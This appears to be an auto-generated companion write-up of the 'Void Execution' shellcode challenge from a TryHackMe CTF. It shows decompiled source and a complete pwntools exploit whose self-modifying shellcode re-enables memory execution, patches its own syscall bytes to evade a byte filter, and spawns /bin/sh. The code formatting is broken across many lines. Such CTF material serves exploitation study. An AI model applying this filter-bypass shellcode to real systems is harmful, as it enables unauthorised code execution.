# Void Execution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-41C6B6AF4A76FDBF`
> Repository: url/www-ztz0-com-edb2daa99a
> Original path: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/void-execution
> Source: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/void-execution
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Unknown
**Difficulty:** 

## Description

Shellcode Challenge 3 Void Execution Flag: <REDACTED_FLAG>

## Concept

Shellcode Challenge 3 Void Execution Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Void Execution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** int
 __fastcall 
main
(
int
 argc
,
 const
 char
 **
argv
,
 const
 char
 **
envp)

{

  void
 *
s;
 // [rsp+8h] [rbp-8h]

  setup(argc
,
 argv
,
 envp)
;

  s 
=
 mmap((
void
 *
)
0x
C0DE0000
LL
,
 0x
64
uLL
,
 7
,
 34
,
 -
1
,
 0
LL
)
;

  memset(s
,
 0
,
 0x
64
uLL
)
;

  puts(
"\nSend to void execution: "
)
;

  read(
0
,
 s
,
 0x
64
uLL
)
;

  puts(
"\nvoided!\n"
)
;

  if
 ( (
unsigned
 __int8)
forbidden(s)
 )

    exit(
1
)
;

  mprotect(s
,
 0x
64
uLL
,
 4
)
;

  ((
void
 (
*
)
(
void
))s)();

  return
 0
;

}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** __int64 __fastcall 
forbidden
(__int64 a1)

{

  unsigned
 __int64 i;
 // [rsp+10h] [rbp-10h]

  for
 ( i 
=
 0
LL
; i 
<=
 0x
62
; 
++
i )

  {

    if
 ( 
*
(_BYTE 
*
)(a1 
+
 i) 
==
 15
 ||
 *
(_BYTE 
*
)(a1 
+
 i) 
==
 0x
CD
 &&
 *
(_BYTE 
*
)(i 
+
 1
 +
 a1) 
==
 0x
80
 )

    {

      puts(
"Forbidden!"
)
;

      return
 1
LL
;

    }

  }

  return
 0
LL
;

}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** lea
 rbx
, [
r13
 - main + mprotect]

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** mov
 rdi
, 
0xC0DE0000

mov
 rsi
, 
0x64

mov
 rdx
, 
0x7

call
 rbx

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from
 pwn 
import
 *

binary 
=
 './voidexec'

context
.
log_level 
=
 'debug'

context
.
binary 
=
 binary

e 
=
 ELF
(binary)

r 
=
 process
(binary)

# r = remote('{target_ip}', 9008)

shellcode 
=
 asm
(
f
'''

    lea rbx, [r13 - 
{
e.sym[
'main'
]
}
 + 
{
e.plt[
'mprotect'
]
}
]

    mov rdi, 0xC0DE0000

    mov rsi, 0x64

    mov rdx, 0x7

    call rbx

    mov rax, 0x3b

    mov rdi, 0x68732f6e69622f

    push rdi

    mov rdi, rsp

    xor rsi, rsi

    xor rdx, rdx

    inc byte ptr [rip + syscall]

    inc byte ptr [rip + syscall + 1]

    

syscall:

    .byte 0x0e, 0x04

'''
)

log
.
info
(
f
'Length of shellcode: 
{
len
(shellcode)
}
'
)

r
.
recvuntil
(
b
'Send to void execution: '
)

r
.
sendline
(shellcode)

r
.
interactive
()
```

## Source

- Repository: `url/www-ztz0-com-edb2daa99a`
- Path: `https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/void-execution`
- Commit: ``
- URL: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/void-execution
- Source: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/void-execution/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
